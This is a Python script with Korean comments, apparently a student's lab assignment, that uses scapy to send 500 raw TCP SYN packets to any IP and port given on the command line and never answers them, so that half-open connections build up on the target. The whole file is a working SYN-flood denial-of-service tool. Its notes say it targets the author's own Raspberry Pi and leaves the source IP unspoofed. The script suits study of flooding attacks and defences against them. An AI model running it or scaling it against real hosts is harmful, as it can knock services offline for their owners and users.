"""
7주차: Flooding 트래픽 발생 스크립트 (1) - SYN Flood
- 3주차에 정한 공격 범위(UDP Flood, SYN Flood) 중 SYN Flood 담당.
- socket.connect()는 OS가 3-way handshake를 알아서 끝까지 완료시켜버리므로
  "진짜 half-open(SYN만 보내고 ACK을 안 보내는 상태)"을 만들 수 없다.
  그래서 scapy로 패킷을 직접 만들어서 SYN만 보내고 그 뒤를 응답하지 않는다.
- 주의: 이 스크립트는 raw socket 권한이 필요해서 관리자 권한으로 실행해야 한다.
    맥/리눅스: sudo python3 syn_flood.py <대상IP> <대상포트>
- 출발지 IP는 스푸핑하지 않는다(실제 내 IP 그대로) — 이번 주차는 "핸드셰이크를
  의도적으로 미완성 상태로 둔다"는 메커니즘 검증이 목적이고, 스푸핑은 범위 밖.
"""

import sys
import random
from scapy.all import IP, TCP, send, RandShort

PACKET_COUNT = 500   # 몇 개의 SYN 패킷을 보낼지
VERBOSE_EVERY = 50


def main():
    if len(sys.argv) < 3:
        print("사용법: sudo python3 syn_flood.py <대상IP> <대상포트>")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])

    print(f"대상: {target_ip}:{target_port}")
    print(f"SYN 패킷 {PACKET_COUNT}개를 전송합니다 (ACK은 보내지 않음 -> half-open 유도)")

    for i in range(PACKET_COUNT):
        src_port = RandShort()  # 매번 다른 출발지 포트 (같은 포트로 반복하면 OS가 재사용 처리함)
        ip_layer = IP(dst=target_ip)
        tcp_layer = TCP(sport=src_port, dport=target_port, flags="S", seq=random.randint(0, 2**32 - 1))
        packet = ip_layer / tcp_layer

        send(packet, verbose=0)

        if (i + 1) % VERBOSE_EVERY == 0:
            print(f"  {i + 1}/{PACKET_COUNT} 전송")

    print("전송 완료. 서버 쪽에서 SYN_RECV 상태 연결이 쌓이는지 확인 필요")
    print("(라즈베리파이에서: ss -tn state syn-recv  또는  netstat -tn | grep SYN_RECV)")


if __name__ == "__main__":
    main()
